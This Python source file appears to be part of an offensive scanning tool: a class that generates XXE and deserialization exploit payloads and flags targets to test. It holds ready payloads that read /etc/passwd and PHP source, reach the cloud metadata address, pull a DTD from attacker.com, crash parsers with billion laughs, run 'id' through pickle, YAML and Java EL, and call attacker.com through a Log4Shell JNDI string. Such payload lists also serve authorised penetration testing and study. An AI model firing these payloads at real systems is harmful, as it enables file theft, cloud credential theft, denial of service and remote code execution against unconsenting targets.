import re
from typing import Dict, List, Any


class XXEDeserExploits:
    """XXE and Deserialization exploit generator.
    
    XXE: Read files, SSRF, DoS via billion laughs
    Deserialization: PHP unserialize, Java ObjectInputStream, Python pickle, .NET BinaryFormatter
    """

    def generate_xxe_exploits(self, url: str, context: Dict = None) -> List[Dict]:
        return [
            {
                'name': 'Classic XXE File Read',
                'payload': '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>',
                'detection': 'root:x: in response',
                'severity': 'CRITICAL',
                'type': 'xxe',
            },
            {
                'name': 'XXE PHP Filter',
                'payload': '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">]><root>&xxe;</root>',
                'detection': 'base64 encoded PHP source',
                'severity': 'CRITICAL',
                'type': 'xxe',
            },
            {
                'name': 'XXE SSRF to Internal',
                'payload': '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>',
                'detection': 'ami-id, instance-id',
                'severity': 'CRITICAL',
                'type': 'xxe',
            },
            {
                'name': 'Blind XXE OOB',
                'payload': '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/xxe.dtd">%xxe;]><root>test</root>',
                'detection': 'attacker server receives request',
                'severity': 'CRITICAL',
                'type': 'xxe',
            },
            {
                'name': 'Billion Laughs DoS',
                'payload': '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;"><!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">]><root>&lol3;</root>',
                'detection': 'server crash or timeout',
                'severity': 'HIGH',
                'type': 'xxe',
            },
            {
                'name': 'XXE via SVG',
                'payload': '<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>',
                'detection': 'hostname in response',
                'severity': 'CRITICAL',
                'type': 'xxe',
            },
            {
                'name': 'XXE via SOAP',
                'payload': '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><test>&xxe;</test></soap:Body></soap:Envelope>',
                'detection': 'file contents in SOAP response',
                'severity': 'CRITICAL',
                'type': 'xxe',
            },
            {
                'name': 'XXE Parameter Entity',
                'payload': '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd">%xxe;]><root>test</root>',
                'detection': 'file contents leaked',
                'severity': 'CRITICAL',
                'type': 'xxe',
            },
        ]

    def generate_deser_exploits(self, tech: str = 'auto') -> List[Dict]:
        exploits = []
        
        # PHP Deserialization
        exploits.extend([
            {
                'name': 'PHP Object Injection',
                'payload': 'O:8:"stdClass":0:{}',
                'detection': 'serialized object in response',
                'severity': 'CRITICAL',
                'type': 'deserialization',
                'tech': 'PHP',
            },
            {
                'name': 'PHP Phar Deserialization',
                'payload': 'phar://uploads/shell.jpg/test.txt',
                'detection': 'code execution via phar:// wrapper',
                'severity': 'CRITICAL',
                'type': 'deserialization',
                'tech': 'PHP',
            },
            {
                'name': 'PHP Type Juggling',
                'payload': "password: 0e12345 (equals 0e99999 due to loose comparison)",
                'detection': 'auth bypass with different passwords that hash to same 0e...',
                'severity': 'HIGH',
                'type': 'deserialization',
                'tech': 'PHP',
            },
        ])
        
        # Java Deserialization
        exploits.extend([
            {
                'name': 'Java ObjectInputStream RCE',
                'payload': 'ysoserial CommonsCollections1 payload',
                'detection': 'command execution',
                'severity': 'CRITICAL',
                'type': 'deserialization',
                'tech': 'Java',
            },
            {
                'name': 'Java EL Injection',
                'payload': '${Runtime.getRuntime().exec("id")}',
                'detection': 'command output',
                'severity': 'CRITICAL',
                'type': 'deserialization',
                'tech': 'Java',
            },
            {
                'name': 'Log4Shell (JNDI)',
                'payload': '${jndi:ldap://attacker.com/exploit}',
                'detection': 'attacker receives callback',
                'severity': 'CRITICAL',
                'type': 'deserialization',
                'tech': 'Java',
            },
            {
                'name': 'Spring4Shell',
                'payload': 'class.module.classLoader.resources.context.parent.pipeline.first.pattern=...',
                'detection': 'webshell written',
                'severity': 'CRITICAL',
                'type': 'deserialization',
                'tech': 'Java',
            },
        ])
        
        # Python Deserialization
        exploits.extend([
            {
                'name': 'Python Pickle RCE',
                'payload': "cos\nsystem\n(S'id'\ntR.",
                'detection': 'command execution',
                'severity': 'CRITICAL',
                'type': 'deserialization',
                'tech': 'Python',
            },
            {
                'name': 'Python YAML RCE',
                'payload': "!!python/object/apply:os.system ['id']",
                'detection': 'command output',
                'severity': 'CRITICAL',
                'type': 'deserialization',
                'tech': 'Python',
            },
            {
                'name': 'Werkzeug Debugger RCE',
                'payload': 'Access /console with debugger PIN',
                'detection': 'interactive Python console',
                'severity': 'CRITICAL',
                'type': 'deserialization',
                'tech': 'Python',
            },
        ])
        
        # .NET Deserialization
        exploits.extend([
            {
                'name': '.NET ViewState Deserialization',
                'payload': 'Modify __VIEWSTATE with known machine key',
                'detection': 'RCE via ViewState',
                'severity': 'CRITICAL',
                'type': 'deserialization',
                'tech': '.NET',
            },
            {
                'name': '.NET BinaryFormatter',
                'payload': 'ysoserial.net payload',
                'detection': 'command execution',
                'severity': 'CRITICAL',
                'type': 'deserialization',
                'tech': '.NET',
            },
        ])
        
        # Ruby Deserialization
        exploits.extend([
            {
                'name': 'Ruby Marshal RCE',
                'payload': 'Marshal.load with crafted object',
                'detection': 'command execution',
                'severity': 'CRITICAL',
                'type': 'deserialization',
                'tech': 'Ruby',
            },
            {
                'name': 'Rails YAML Deserialization',
                'payload': 'YAML.load with ERB template',
                'detection': 'RCE via YAML',
                'severity': 'CRITICAL',
                'type': 'deserialization',
                'tech': 'Ruby',
            },
        ])
        
        return exploits

    def detect_xxxe_indicators(self, body: str, headers: Dict) -> List[Dict]:
        """Detect if target might be vulnerable to XXE."""
        findings = []
        
        # XML content type
        ct = headers.get('Content-Type', headers.get('content-type', ''))
        if 'xml' in ct.lower():
            findings.append({
                'type': 'xml_endpoint',
                'severity': 'HIGH',
                'detail': 'XML content type detected — test for XXE',
                'confidence': 0.8,
            })
        
        # SOAP endpoint
        if 'soap' in body.lower() or 'envelope' in body.lower():
            findings.append({
                'type': 'soap_endpoint',
                'severity': 'HIGH',
                'detail': 'SOAP endpoint detected — test for XXE',
                'confidence': 0.7,
            })
        
        # XML parsing indicators
        if '<?xml' in body or '<!DOCTYPE' in body:
            findings.append({
                'type': 'xml_parsing',
                'severity': 'MEDIUM',
                'detail': 'XML parsing detected — test for XXE injection',
                'confidence': 0.6,
            })
        
        return findings

    def detect_deser_indicators(self, body: str, headers: Dict) -> List[Dict]:
        """Detect if target might be vulnerable to deserialization."""
        findings = []
        
        # PHP serialization
        if re.search(r'O:\d+:"[^"]+":\d+:\{', body):
            findings.append({
                'type': 'php_serialized',
                'severity': 'CRITICAL',
                'detail': 'PHP serialized object detected in response',
                'confidence': 0.9,
            })
        
        # Java serialization
        if re.search(r'rO0AB|aced0005', body):
            findings.append({
                'type': 'java_serialized',
                'severity': 'CRITICAL',
                'detail': 'Java serialized object detected',
                'confidence': 0.9,
            })
        
        # .NET ViewState
        if '__VIEWSTATE' in body:
            findings.append({
                'type': 'viewstate',
                'severity': 'MEDIUM',
                'detail': 'ASP.NET ViewState detected — test for deserialization',
                'confidence': 0.6,
            })
        
        # JWT tokens
        if re.search(r'eyJ[A-Za-z0-9_-]+\.eyJ', body):
            findings.append({
                'type': 'jwt_detected',
                'severity': 'MEDIUM',
                'detail': 'JWT token detected — test for alg:none and weak secrets',
                'confidence': 0.7,
            })
        
        return findings